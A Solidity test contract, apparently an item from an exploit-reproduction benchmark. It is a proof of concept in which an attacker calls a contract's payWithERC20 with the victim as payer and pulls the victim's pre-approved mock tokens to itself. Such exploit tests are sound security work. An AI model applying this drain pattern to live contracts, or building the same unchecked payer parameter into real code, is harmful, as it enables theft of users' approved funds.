// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";
import "../MockERC20.sol";

contract Exploit_580_L10_r1 is ExhibitHarness {
    address internal victim;
    address internal attacker;
    uint256 internal constant AMOUNT = 100e18;

    function setupVictim() private {
        victim = address(0xBEEF);
        attacker = address(0xCAFE);
        mockToken.mint(victim, 1000e18);
        vm.prank(victim);
        mockToken.approve(address(blueprint), type(uint256).max);
    }

    function exploit() internal override {
        _impact("token_decimals", 18);
        _victim(victim);
        _attacker(attacker);
        _protocol(address(blueprint));
        _measureToken(address(mockToken));

        setupVictim();

        vm.prank(attacker);
        blueprint.payWithERC20(address(mockToken), AMOUNT, victim, attacker);

        assertEq(mockToken.balanceOf(attacker), AMOUNT, "attacker did not drain victim");
    }
}
